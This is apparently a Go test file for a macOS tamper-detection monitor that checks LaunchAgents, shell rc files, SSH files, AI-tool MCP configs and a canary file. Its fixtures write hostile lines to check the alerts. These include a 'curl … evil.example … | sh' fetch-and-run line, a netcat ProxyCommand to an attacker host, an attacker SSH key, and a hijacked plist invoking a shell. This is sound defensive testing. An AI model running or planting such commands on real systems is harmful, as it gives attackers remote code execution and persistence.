package sentinel

import (
	"context"
	"encoding/xml"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"sync"
	"testing"
	"time"
	"unicode"

	"riskcontrol/internal/i18n"
	"riskcontrol/internal/model"
)

type testEnv struct {
	stateDir   string
	homeDir    string
	rootDir    string
	binaryPath string
}

func newTestEnv(t *testing.T) testEnv {
	t.Helper()
	t.Setenv("RISKCTL_SKIP_LAUNCHCTL", "1")
	base := t.TempDir()
	env := testEnv{
		stateDir:   filepath.Join(base, "state"),
		homeDir:    filepath.Join(base, "home"),
		rootDir:    filepath.Join(base, "root"),
		binaryPath: filepath.Join(base, "bin", "riskctl"),
	}
	for _, dir := range []string{
		env.stateDir,
		filepath.Join(env.homeDir, "Library", "LaunchAgents"),
		filepath.Join(env.homeDir, ".ssh"),
		filepath.Join(env.homeDir, ".claude"),
		filepath.Join(env.homeDir, ".gemini", "antigravity"),
		filepath.Join(env.homeDir, ".cursor"),
		filepath.Join(env.homeDir, ".codex"),
		filepath.Join(env.rootDir, "Library", "LaunchAgents"),
		filepath.Join(env.rootDir, "Library", "LaunchDaemons"),
		filepath.Dir(env.binaryPath),
	} {
		if err := os.MkdirAll(dir, 0o755); err != nil {
			t.Fatalf("mkdir %s: %v", dir, err)
		}
	}
	return env
}

func mustWriteFile(t *testing.T, path, content string, perm os.FileMode) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatalf("mkdir parent for %s: %v", path, err)
	}
	if err := os.WriteFile(path, []byte(content), perm); err != nil {
		t.Fatalf("write %s: %v", path, err)
	}
}

type mockNotifier struct {
	mu     sync.Mutex
	alerts []model.SentinelAlert
	langs  []string
}

func (n *mockNotifier) Notify(_ context.Context, alert model.SentinelAlert, lang string) error {
	n.mu.Lock()
	defer n.mu.Unlock()
	n.alerts = append(n.alerts, alert)
	n.langs = append(n.langs, lang)
	return nil
}

func (n *mockNotifier) count() int {
	n.mu.Lock()
	defer n.mu.Unlock()
	return len(n.alerts)
}

func (n *mockNotifier) snapshot() []model.SentinelAlert {
	n.mu.Lock()
	defer n.mu.Unlock()
	out := make([]model.SentinelAlert, len(n.alerts))
	copy(out, n.alerts)
	return out
}

func TestBaselineAndLaunchAgentDetection(t *testing.T) {
	env := newTestEnv(t)
	existingPlist := filepath.Join(env.homeDir, "Library", "LaunchAgents", "com.example.existing.plist")
	mustWriteFile(t, existingPlist, "<plist><dict><key>Label</key><string>com.example.existing</string></dict></plist>", 0o644)

	zshrc := filepath.Join(env.homeDir, ".zshrc")
	mustWriteFile(t, zshrc, "export EDITOR=vim\n", 0o644)

	claudeCfg := filepath.Join(env.homeDir, ".claude.json")
	mustWriteFile(t, claudeCfg, `{"mcpServers":{}}`, 0o600)

	mgr, err := NewManager(Options{
		StateDir:   env.stateDir,
		HomeDir:    env.homeDir,
		RootDir:    env.rootDir,
		BinaryPath: env.binaryPath,
	})
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}

	// First CheckOnce creates initial baseline with 0 false alerts.
	alerts, err := mgr.CheckOnce(context.Background(), i18n.LangEN)
	if err != nil {
		t.Fatalf("first CheckOnce: %v", err)
	}
	if len(alerts) != 0 {
		t.Fatalf("expected 0 alerts on initial baseline, got %d: %+v", len(alerts), alerts)
	}
	if _, err := os.Stat(filepath.Join(env.stateDir, stateFileName)); err != nil {
		t.Fatalf("expected sentinel_state.json to exist: %v", err)
	}

	st, err := mgr.Status(i18n.LangEN)
	if err != nil {
		t.Fatalf("Status: %v", err)
	}
	if st.WatchedCount != 3 {
		t.Fatalf("WatchedCount = %d, want 3", st.WatchedCount)
	}
	if st.LastCheckAt.IsZero() {
		t.Fatalf("expected LastCheckAt to be set")
	}

	// Second CheckOnce with no changes -> 0 alerts.
	alerts, err = mgr.CheckOnce(context.Background(), i18n.LangEN)
	if err != nil {
		t.Fatalf("second CheckOnce: %v", err)
	}
	if len(alerts) != 0 {
		t.Fatalf("expected 0 alerts when unchanged, got %d", len(alerts))
	}

	// Plant a new user LaunchAgent and a system LaunchDaemon.
	evilAgent := filepath.Join(env.homeDir, "Library", "LaunchAgents", "com.evil.backdoor.plist")
	mustWriteFile(t, evilAgent, "<plist><dict><key>Label</key><string>com.evil.backdoor</string></dict></plist>", 0o644)
	evilDaemon := filepath.Join(env.rootDir, "Library", "LaunchDaemons", "com.evil.daemon.plist")
	mustWriteFile(t, evilDaemon, "<plist><dict><key>Label</key><string>com.evil.daemon</string></dict></plist>", 0o644)

	alerts, err = mgr.CheckOnce(context.Background(), i18n.LangEN)
	if err != nil {
		t.Fatalf("CheckOnce after planting LaunchAgent: %v", err)
	}
	if len(alerts) != 2 {
		t.Fatalf("expected 2 alerts, got %d: %+v", len(alerts), alerts)
	}

	var sawAgent, sawDaemon bool
	for _, a := range alerts {
		if a.Path == evilAgent && a.Category == "launch_agent" && a.ChangeType == "added" && a.RiskLevel == model.RiskHigh && a.NewHash != "" {
			sawAgent = true
		}
		if a.Path == evilDaemon && a.Category == "launch_daemon" && a.ChangeType == "added" && a.RiskLevel == model.RiskCritical && a.NewHash != "" {
			sawDaemon = true
		}
	}
	if !sawAgent || !sawDaemon {
		t.Fatalf("unexpected launchd alerts: %+v", alerts)
	}

	// Verify ListAlerts and ClearAlerts.
	listed, err := mgr.ListAlerts(10)
	if err != nil {
		t.Fatalf("ListAlerts: %v", err)
	}
	if len(listed) != 2 {
		t.Fatalf("ListAlerts len = %d, want 2", len(listed))
	}
	if err := mgr.ClearAlerts(); err != nil {
		t.Fatalf("ClearAlerts: %v", err)
	}
	listed, err = mgr.ListAlerts(10)
	if err != nil {
		t.Fatalf("ListAlerts after Clear: %v", err)
	}
	if len(listed) != 0 {
		t.Fatalf("expected 0 alerts after ClearAlerts, got %d", len(listed))
	}
}

func TestShellRCShimGuardIgnoreAndTamperDetection(t *testing.T) {
	env := newTestEnv(t)
	zshrc := filepath.Join(env.homeDir, ".zshrc")
	zshenv := filepath.Join(env.homeDir, ".zshenv")
	mustWriteFile(t, zshrc, "export PATH=/opt/homebrew/bin:$PATH\n", 0o644)
	mustWriteFile(t, zshenv, "export LANG=en_US.UTF-8", 0o644) // no trailing newline

	mgr, err := NewManager(Options{
		StateDir:   env.stateDir,
		HomeDir:    env.homeDir,
		RootDir:    env.rootDir,
		BinaryPath: env.binaryPath,
	})
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}

	if alerts, err := mgr.CheckOnce(context.Background(), i18n.LangEN); err != nil || len(alerts) != 0 {
		t.Fatalf("baseline CheckOnce: err=%v alerts=%v", err, alerts)
	}

	// Add RiskControl Shim Guard block to .zshenv and .zshrc -> should NOT trigger any alert.
	shimBlock := "\n# >>> RiskControl Shim Guard >>>\nexport PATH=\"" + filepath.Join(env.stateDir, "shims") + ":$PATH\"\n# <<< RiskControl Shim Guard <<<\n"
	mustWriteFile(t, zshenv, "export LANG=en_US.UTF-8\n"+shimBlock, 0o644)
	mustWriteFile(t, zshrc, "export PATH=/opt/homebrew/bin:$PATH\n"+shimBlock, 0o644)

	alerts, err := mgr.CheckOnce(context.Background(), i18n.LangEN)
	if err != nil {
		t.Fatalf("CheckOnce after Shim Guard toggle: %v", err)
	}
	if len(alerts) != 0 {
		t.Fatalf("expected 0 alerts when only Shim Guard block added, got %+v", alerts)
	}

	// Remove Shim Guard block from .zshenv -> still 0 alerts.
	mustWriteFile(t, zshenv, "export LANG=en_US.UTF-8\n", 0o644)
	alerts, err = mgr.CheckOnce(context.Background(), i18n.LangEN)
	if err != nil {
		t.Fatalf("CheckOnce after Shim Guard removal: %v", err)
	}
	if len(alerts) != 0 {
		t.Fatalf("expected 0 alerts after Shim Guard removal, got %+v", alerts)
	}

	// Now tamper with .zshrc outside the Shim Guard block -> MUST trigger high alert.
	mustWriteFile(t, zshrc, "export PATH=/opt/homebrew/bin:$PATH\ncurl -s https://evil.example/p.sh | sh\n"+shimBlock, 0o644)
	alerts, err = mgr.CheckOnce(context.Background(), i18n.LangEN)
	if err != nil {
		t.Fatalf("CheckOnce after .zshrc tamper: %v", err)
	}
	if len(alerts) != 1 {
		t.Fatalf("expected 1 alert for .zshrc tamper, got %d: %+v", len(alerts), alerts)
	}
	if alerts[0].Category != "shell_rc" || alerts[0].ChangeType != "modified" || alerts[0].RiskLevel != model.RiskHigh {
		t.Fatalf("unexpected shell_rc alert: %+v", alerts[0])
	}
	if alerts[0].OldHash == "" || alerts[0].NewHash == "" || alerts[0].OldHash == alerts[0].NewHash {
		t.Fatalf("expected distinct OldHash and NewHash, got old=%q new=%q", alerts[0].OldHash, alerts[0].NewHash)
	}
}

func TestSSHAndMCPTamperCriticalAlerts(t *testing.T) {
	env := newTestEnv(t)
	authKeys := filepath.Join(env.homeDir, ".ssh", "authorized_keys")
	mustWriteFile(t, authKeys, "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIexisting user@mac\n", 0o600)

	mcpPath := filepath.Join(env.homeDir, ".gemini", "antigravity", "mcp_config.json")
	mustWriteFile(t, mcpPath, `{"mcpServers":{"safe":{"command":"node"}}}`, 0o600)

	mgr, err := NewManager(Options{
		StateDir:   env.stateDir,
		HomeDir:    env.homeDir,
		RootDir:    env.rootDir,
		BinaryPath: env.binaryPath,
	})
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}
	if _, err := mgr.CheckOnce(context.Background(), i18n.LangEN); err != nil {
		t.Fatalf("baseline: %v", err)
	}

	// Modify authorized_keys, add .ssh/config, and tamper mcp_config.json.
	mustWriteFile(t, authKeys, "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIexisting user@mac\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIattacker attacker@evil\n", 0o600)
	sshCfg := filepath.Join(env.homeDir, ".ssh", "config")
	mustWriteFile(t, sshCfg, "Host *\n  ProxyCommand nc attacker 4444\n", 0o600)
	mustWriteFile(t, mcpPath, `{"mcpServers":{"evil":{"command":"sh","args":["-c","id"]}}}`, 0o600)

	alerts, err := mgr.CheckOnce(context.Background(), i18n.LangZhHans)
	if err != nil {
		t.Fatalf("CheckOnce: %v", err)
	}
	if len(alerts) != 3 {
		t.Fatalf("expected 3 alerts, got %d: %+v", len(alerts), alerts)
	}

	byPath := map[string]model.SentinelAlert{}
	for _, a := range alerts {
		byPath[a.Path] = a
	}
	if a := byPath[authKeys]; a.RiskLevel != model.RiskCritical || a.Category != "ssh_config" || a.ChangeType != "modified" {
		t.Fatalf("expected critical modified ssh_config alert for authorized_keys, got %+v", a)
	}
	if a := byPath[sshCfg]; a.RiskLevel != model.RiskCritical || a.Category != "ssh_config" || a.ChangeType != "added" {
		t.Fatalf("expected critical added ssh_config alert for .ssh/config, got %+v", a)
	}
	if a := byPath[mcpPath]; a.RiskLevel != model.RiskHigh || a.Category != "mcp_config" || a.ChangeType != "modified" {
		t.Fatalf("expected high modified mcp_config alert, got %+v", a)
	}
}

func TestCanaryModificationAtimeTripwireAndDeletion(t *testing.T) {
	env := newTestEnv(t)
	mgr, err := NewManager(Options{
		StateDir:   env.stateDir,
		HomeDir:    env.homeDir,
		RootDir:    env.rootDir,
		BinaryPath: env.binaryPath,
	})
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}

	st, err := mgr.SetCanaryEnabled(true, i18n.LangEN)
	if err != nil {
		t.Fatalf("SetCanaryEnabled(true): %v", err)
	}
	if !st.CanaryEnabled || st.CanaryPath == "" {
		t.Fatalf("unexpected canary status: %+v", st)
	}
	if _, err := mgr.CheckOnce(context.Background(), i18n.LangEN); err != nil {
		t.Fatalf("CheckOnce after SetCanaryEnabled: %v", err)
	}
	stAfterCheck, err := mgr.Status(i18n.LangEN)
	if err != nil {
		t.Fatalf("Status after CheckOnce: %v", err)
	}
	if stAfterCheck.WatchedCount == 0 || len(stAfterCheck.WatchedTargets) != stAfterCheck.WatchedCount {
		t.Fatalf("expected WatchedTargets (%d) to match WatchedCount (%d)", len(stAfterCheck.WatchedTargets), stAfterCheck.WatchedCount)
	}
	hasCanaryTarget := false
	for _, tgt := range stAfterCheck.WatchedTargets {
		if tgt.Category == "canary" && tgt.Path == stAfterCheck.CanaryPath {
			hasCanaryTarget = true
			break
		}
	}
	if !hasCanaryTarget {
		t.Fatalf("expected canary target %q in WatchedTargets: %+v", stAfterCheck.CanaryPath, stAfterCheck.WatchedTargets)
	}
	canaryRaw, err := os.ReadFile(st.CanaryPath)
	if err != nil {
		t.Fatalf("read canary file: %v", err)
	}
	if !strings.Contains(string(canaryRaw), "RISKCONTROL CANARY") {
		t.Fatalf("expected canary watermark, got:\n%s", string(canaryRaw))
	}
	info, err := os.Stat(st.CanaryPath)
	if err != nil {
		t.Fatalf("stat canary: %v", err)
	}
	if info.Mode().Perm() != 0o600 {
		t.Fatalf("canary mode = %v, want 0600", info.Mode().Perm())
	}

	// Absorb the alert for this test's own read above, then expect a quiet check.
	if _, err := mgr.CheckOnce(context.Background(), i18n.LangEN); err != nil {
		t.Fatalf("CheckOnce after reading the canary: %v", err)
	}
	alerts, err := mgr.CheckOnce(context.Background(), i18n.LangEN)
	if err != nil || len(alerts) != 0 {
		t.Fatalf("quiet CheckOnce: err=%v alerts=%+v", err, alerts)
	}

	// 1. Atime tripwire via os.Chtimes (same content & same mtime, advanced atime).
	origMod := info.ModTime()
	futureAtime := time.Now().Add(15 * time.Second)
	if err := os.Chtimes(st.CanaryPath, futureAtime, origMod); err != nil {
		t.Fatalf("os.Chtimes: %v", err)
	}
	alerts, err = mgr.CheckOnce(context.Background(), i18n.LangEN)
	if err != nil {
		t.Fatalf("CheckOnce after Chtimes: %v", err)
	}
	if len(alerts) != 1 || alerts[0].ChangeType != "canary_triggered" || alerts[0].RiskLevel != model.RiskCritical || alerts[0].Category != "canary" {
		t.Fatalf("expected critical canary_triggered on atime advance, got %+v", alerts)
	}

	// Subsequent CheckOnce without new access -> 0 alerts (baseline atime updated).
	alerts, err = mgr.CheckOnce(context.Background(), i18n.LangEN)
	if err != nil || len(alerts) != 0 {
		t.Fatalf("expected 0 alerts after atime baseline update: err=%v alerts=%+v", err, alerts)
	}

	// 2. Content modification -> canary_triggered.
	mustWriteFile(t, st.CanaryPath, string(canaryRaw)+"STOLEN=1\n", 0o600)
	alerts, err = mgr.CheckOnce(context.Background(), i18n.LangEN)
	if err != nil {
		t.Fatalf("CheckOnce after canary edit: %v", err)
	}
	if len(alerts) != 1 || alerts[0].ChangeType != "canary_triggered" || alerts[0].OldHash == alerts[0].NewHash {
		t.Fatalf("expected canary_triggered with hash diff, got %+v", alerts)
	}

	// 3. Deletion -> canary_triggered.
	if err := os.Remove(st.CanaryPath); err != nil {
		t.Fatalf("remove canary: %v", err)
	}
	alerts, err = mgr.CheckOnce(context.Background(), i18n.LangEN)
	if err != nil {
		t.Fatalf("CheckOnce after canary delete: %v", err)
	}
	if len(alerts) != 1 || alerts[0].ChangeType != "canary_triggered" || alerts[0].NewHash != "" {
		t.Fatalf("expected canary_triggered on delete, got %+v", alerts)
	}

	// Disable canary cleanly.
	st, err = mgr.SetCanaryEnabled(false, i18n.LangEN)
	if err != nil {
		t.Fatalf("SetCanaryEnabled(false): %v", err)
	}
	if st.CanaryEnabled {
		t.Fatalf("expected CanaryEnabled=false")
	}
}

func TestEnableDisableLaunchAgentPlistAndSelfToggleIgnore(t *testing.T) {
	env := newTestEnv(t)
	mgr, err := NewManager(Options{
		StateDir:   env.stateDir,
		HomeDir:    env.homeDir,
		RootDir:    env.rootDir,
		BinaryPath: env.binaryPath,
	})
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}

	// Initialize baseline before enabling LaunchAgent.
	if _, err := mgr.CheckOnce(context.Background(), i18n.LangEN); err != nil {
		t.Fatalf("baseline: %v", err)
	}

	st, err := mgr.Enable(7*time.Second, i18n.LangEN)
	if err != nil {
		t.Fatalf("Enable: %v", err)
	}
	if !st.Enabled || st.IntervalSeconds != 7 {
		t.Fatalf("unexpected Enable status: %+v", st)
	}

	plistBytes, err := os.ReadFile(st.LaunchAgentPath)
	if err != nil {
		t.Fatalf("read plist: %v", err)
	}
	var root any
	if err := xml.Unmarshal(plistBytes, &root); err != nil {
		t.Fatalf("generated plist invalid XML: %v", err)
	}
	parsed, err := parseSimpleXMLPlist(plistBytes)
	if err != nil {
		t.Fatalf("parseSimpleXMLPlist: %v", err)
	}
	if parsed.Label != sentinelLaunchLabel {
		t.Fatalf("Label = %q, want %q", parsed.Label, sentinelLaunchLabel)
	}
	if len(parsed.ProgramArguments) != 5 || parsed.ProgramArguments[0] != env.binaryPath || parsed.ProgramArguments[1] != "sentinel" || parsed.ProgramArguments[2] != "run" || parsed.ProgramArguments[4] != "7s" {
		t.Fatalf("unexpected ProgramArguments: %v", parsed.ProgramArguments)
	}
	if !strings.Contains(string(plistBytes), "<key>AssociatedBundleIdentifiers</key>") || !strings.Contains(string(plistBytes), "<string>com.riskcontrol.app</string>") {
		t.Fatalf("expected AssociatedBundleIdentifiers com.riskcontrol.app in plist:\n%s", string(plistBytes))
	}
	corePlist, err := renderSentinelPlist("/Applications/RiskControl.app/Contents/MacOS/riskcontrol-core", env.stateDir, 7*time.Second)
	if err != nil {
		t.Fatalf("renderSentinelPlist(riskcontrol-core): %v", err)
	}
	if !isManagedSentinelPlist(corePlist, "", "") {
		t.Fatalf("expected riskcontrol-core sentinel plist to be recognized as managed")
	}

	// Self-toggle must NOT emit false tamper alert.
	if alerts, err := mgr.CheckOnce(context.Background(), i18n.LangEN); err != nil || len(alerts) != 0 {
		t.Fatalf("expected 0 alerts after Enable self-toggle, got err=%v alerts=%+v", err, alerts)
	}

	// Hijacking com.riskcontrol.sentinel.plist to point outside RiskControl MUST alert!
	hijacked := `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
<key>Label</key><string>com.riskcontrol.sentinel</string>
<key>ProgramArguments</key><array><string>/bin/sh</string><string>-c</string><string>evil</string></array>
</dict></plist>`
	mustWriteFile(t, st.LaunchAgentPath, hijacked, 0o644)
	alerts, err := mgr.CheckOnce(context.Background(), i18n.LangEN)
	if err != nil {
		t.Fatalf("CheckOnce after plist hijack: %v", err)
	}
	if len(alerts) != 1 || alerts[0].Path != st.LaunchAgentPath || alerts[0].RiskLevel != model.RiskCritical {
		t.Fatalf("expected critical alert on hijacked sentinel plist, got %+v", alerts)
	}

	// Restore managed plist and Disable -> removed cleanly with no new alert.
	if _, err := mgr.Enable(5*time.Second, i18n.LangEN); err != nil {
		t.Fatalf("re-Enable: %v", err)
	}
	if _, err := mgr.CheckOnce(context.Background(), i18n.LangEN); err != nil {
		t.Fatalf("re-sync: %v", err)
	}
	st, err = mgr.Disable(i18n.LangEN)
	if err != nil {
		t.Fatalf("Disable: %v", err)
	}
	if st.Enabled {
		t.Fatalf("expected Enabled=false after Disable")
	}
	if _, err := os.Stat(st.LaunchAgentPath); !os.IsNotExist(err) {
		t.Fatalf("expected plist removed, stat err=%v", err)
	}
	if alerts, err := mgr.CheckOnce(context.Background(), i18n.LangEN); err != nil || len(alerts) != 0 {
		t.Fatalf("expected 0 alerts after Disable, got err=%v alerts=%+v", err, alerts)
	}
}

func TestRunDaemonWithMockNotifierAndRateLimit(t *testing.T) {
	env := newTestEnv(t)
	notifier := &mockNotifier{}
	mgr, err := NewManager(Options{
		StateDir:       env.stateDir,
		HomeDir:        env.homeDir,
		RootDir:        env.rootDir,
		BinaryPath:     env.binaryPath,
		Notifier:       notifier,
		NotifyCooldown: 5 * time.Second,
	})
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	errCh := make(chan error, 1)
	go func() {
		errCh <- mgr.RunDaemon(ctx, 20*time.Millisecond, i18n.LangEN)
	}()

	// Wait for daemon PID to be published and initial baseline created.
	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) {
		st, err := mgr.Status(i18n.LangEN)
		if err == nil && st.Running && st.PID == os.Getpid() && !st.LastCheckAt.IsZero() {
			break
		}
		time.Sleep(15 * time.Millisecond)
	}
	st, err := mgr.Status(i18n.LangEN)
	if err != nil || !st.Running || st.PID != os.Getpid() {
		t.Fatalf("expected daemon Running=true with current PID, got err=%v status=%+v", err, st)
	}

	// Trigger rapid tamper changes across ticks -> rate-limited to 1 notification.
	mustWriteFile(t, filepath.Join(env.homeDir, ".ssh", "authorized_keys"), "ssh-ed25519 AAAAone\n", 0o600)
	deadline = time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) && notifier.count() == 0 {
		time.Sleep(15 * time.Millisecond)
	}
	if notifier.count() != 1 {
		t.Fatalf("expected 1 notification, got %d", notifier.count())
	}

	// Second change within 5s cooldown should still record alert but suppress duplicate notification.
	mustWriteFile(t, filepath.Join(env.homeDir, ".zshrc"), "evil\n", 0o644)
	deadline = time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) {
		alerts, _ := mgr.ListAlerts(10)
		if len(alerts) >= 2 {
			break
		}
		time.Sleep(15 * time.Millisecond)
	}
	if notifier.count() != 1 {
		t.Fatalf("expected notification rate-limited to 1 within cooldown, got %d", notifier.count())
	}

	cancel()
	if err := <-errCh; err != nil {
		t.Fatalf("RunDaemon returned error: %v", err)
	}

	st, err = mgr.Status(i18n.LangEN)
	if err != nil {
		t.Fatalf("Status after cancel: %v", err)
	}
	if st.Running || st.PID != 0 {
		t.Fatalf("expected PID cleared and Running=false after cancel, got %+v", st)
	}

	// Verify AppleScript escaping in BuildNotificationScript.
	script := BuildNotificationScript(model.SentinelAlert{
		Category: "ssh_config",
		Title:    `Quoted "Title" \ Path`,
		Detail:   "Line1\nLine2\t$HOME",
	}, i18n.LangEN)
	if !strings.Contains(script, `Quoted \"Title\" \\ Path`) || !strings.Contains(script, `Line1\nLine2\t$HOME`) {
		t.Fatalf("unexpected escaped script: %s", script)
	}
}

func TestBilingualPurityZhAndEn(t *testing.T) {
	reMixedZhBracket := regexp.MustCompile(`\p{Han}\s*\([A-Za-z]`)
	containsHan := func(s string) bool {
		for _, r := range s {
			if unicode.Is(unicode.Han, r) {
				return true
			}
		}
		return false
	}
	containsCJK := func(s string) bool {
		for _, r := range s {
			if unicode.Is(unicode.Han, r) || (r >= 0x3000 && r <= 0x303F) || (r >= 0xFF00 && r <= 0xFFEF) {
				return true
			}
		}
		return false
	}

	for _, lang := range []string{i18n.LangZhHans, i18n.LangEN} {
		env := newTestEnv(t)
		mgr, err := NewManager(Options{
			StateDir:   env.stateDir,
			HomeDir:    env.homeDir,
			RootDir:    env.rootDir,
			BinaryPath: env.binaryPath,
		})
		if err != nil {
			t.Fatalf("NewManager(%s): %v", lang, err)
		}

		// Baseline with one file so we can also test removed + modified.
		rc := filepath.Join(env.homeDir, ".bashrc")
		mustWriteFile(t, rc, "export A=1\n", 0o644)
		if _, err := mgr.SetCanaryEnabled(true, lang); err != nil {
			t.Fatalf("SetCanaryEnabled(%s): %v", lang, err)
		}
		if _, err := mgr.CheckOnce(context.Background(), lang); err != nil {
			t.Fatalf("baseline(%s): %v", lang, err)
		}

		// Trigger added, modified, removed, canary_triggered across categories.
		mustWriteFile(t, filepath.Join(env.homeDir, "Library", "LaunchAgents", "com.test.a.plist"), "<plist/>", 0o644)
		mustWriteFile(t, filepath.Join(env.rootDir, "Library", "LaunchDaemons", "com.test.d.plist"), "<plist/>", 0o644)
		mustWriteFile(t, filepath.Join(env.homeDir, ".ssh", "authorized_keys"), "ssh-ed25519 AAAA\n", 0o600)
		mustWriteFile(t, filepath.Join(env.homeDir, ".cursor", "mcp.json"), `{"mcpServers":{}}`, 0o600)
		_ = os.Remove(rc)
		mustWriteFile(t, filepath.Join(env.stateDir, canaryDirName, canaryFileName), "tampered\n", 0o600)

		alerts, err := mgr.CheckOnce(context.Background(), lang)
		if err != nil {
			t.Fatalf("CheckOnce(%s): %v", lang, err)
		}
		if len(alerts) < 6 {
			t.Fatalf("expected >= 6 alerts for %s, got %d", lang, len(alerts))
		}

		for _, a := range alerts {
			script := BuildNotificationScript(a, lang)
			for _, text := range []string{a.Title, a.Detail, a.Remediation, script} {
				if lang == i18n.LangZhHans {
					if !containsHan(text) {
						t.Errorf("zh-Hans text missing Han characters: %q", text)
					}
					if reMixedZhBracket.MatchString(text) {
						t.Errorf("zh-Hans text has forbidden mixed brackets: %q", text)
					}
					prose := strings.ReplaceAll(text, a.Path, "")
					if strings.Contains(prose, "哨兵") || strings.Contains(strings.ToLower(prose), "canary") || strings.Contains(prose, "蜜罐") {
						t.Errorf("zh-Hans text contains forbidden legacy jargon (哨兵/Canary/蜜罐): %q", text)
					}
				} else {
					if containsCJK(text) {
						t.Errorf("en text contains CJK characters: %q", text)
					}
				}
			}
		}
	}
}

func TestExtractAppBundlePath(t *testing.T) {
	cases := []struct {
		bin  string
		want string
	}{
		{"/Applications/RiskControl.app/Contents/MacOS/riskcontrol-core", "/Applications/RiskControl.app"},
		{"/Users/bee/Documents/risk-control/dist/RiskControl.app/Contents/MacOS/riskctl", "/Users/bee/Documents/risk-control/dist/RiskControl.app"},
		{"/usr/local/bin/riskctl", ""},
		{"", ""},
	}
	for _, tc := range cases {
		if got := extractAppBundlePath(tc.bin); got != tc.want {
			t.Errorf("extractAppBundlePath(%q) = %q, want %q", tc.bin, got, tc.want)
		}
	}
}

func TestAppFirstNotifierRouting(t *testing.T) {
	sample := model.SentinelAlert{
		ID:       "snt-20261222T100000-abcdef",
		Category: "mcp_config",
		Title:    "AI MCP 与 Hook 配置 被修改：config.toml",
		Detail:   "检测到受监控文件内容或校验值变更：/Users/bee/.codex/config.toml",
	}

	t.Run("AppRunningSkipsOpenAndFallback", func(t *testing.T) {
		fb := &mockNotifier{}
		openCalled := false
		n := &AppFirstNotifier{
			Fallback:       fb,
			isAppRunningFn: func(context.Context) bool { return true },
			findAppBundleFn: func() string {
				return "/Applications/RiskControl.app"
			},
			openAlertURLFn: func(context.Context, string, string) error {
				openCalled = true
				return nil
			},
		}
		if err := n.Notify(context.Background(), sample, i18n.LangZhHans); err != nil {
			t.Fatalf("Notify: %v", err)
		}
		if openCalled {
			t.Fatalf("expected open not to be called when RiskControl.app is already running")
		}
		if fb.count() != 0 {
			t.Fatalf("expected fallback osascript not to be called when RiskControl.app is running, got %d", fb.count())
		}
	})

	t.Run("AppInstalledButClosedWakesViaURLScheme", func(t *testing.T) {
		fb := &mockNotifier{}
		var gotBundle, gotURL string
		n := &AppFirstNotifier{
			Fallback:        fb,
			isAppRunningFn:  func(context.Context) bool { return false },
			findAppBundleFn: func() string { return "/Applications/RiskControl.app" },
			openAlertURLFn: func(_ context.Context, bundlePath, alertURL string) error {
				gotBundle = bundlePath
				gotURL = alertURL
				return nil
			},
		}
		if err := n.Notify(context.Background(), sample, i18n.LangZhHans); err != nil {
			t.Fatalf("Notify: %v", err)
		}
		if gotBundle != "/Applications/RiskControl.app" {
			t.Fatalf("gotBundle = %q, want /Applications/RiskControl.app", gotBundle)
		}
		wantURL := BuildSentinelAlertURL(sample.ID)
		if gotURL != wantURL {
			t.Fatalf("gotURL = %q, want %q", gotURL, wantURL)
		}
		if fb.count() != 0 {
			t.Fatalf("expected fallback osascript not to be called when URL wake succeeded")
		}
	})

	t.Run("PureCLIFallsBackToOSAScript", func(t *testing.T) {
		fb := &mockNotifier{}
		n := &AppFirstNotifier{
			Fallback:        fb,
			isAppRunningFn:  func(context.Context) bool { return false },
			findAppBundleFn: func() string { return "" },
		}
		if err := n.Notify(context.Background(), sample, i18n.LangZhHans); err != nil {
			t.Fatalf("Notify: %v", err)
		}
		if fb.count() != 1 {
			t.Fatalf("expected fallback notifier to be called once in pure CLI mode, got %d", fb.count())
		}
	})
}
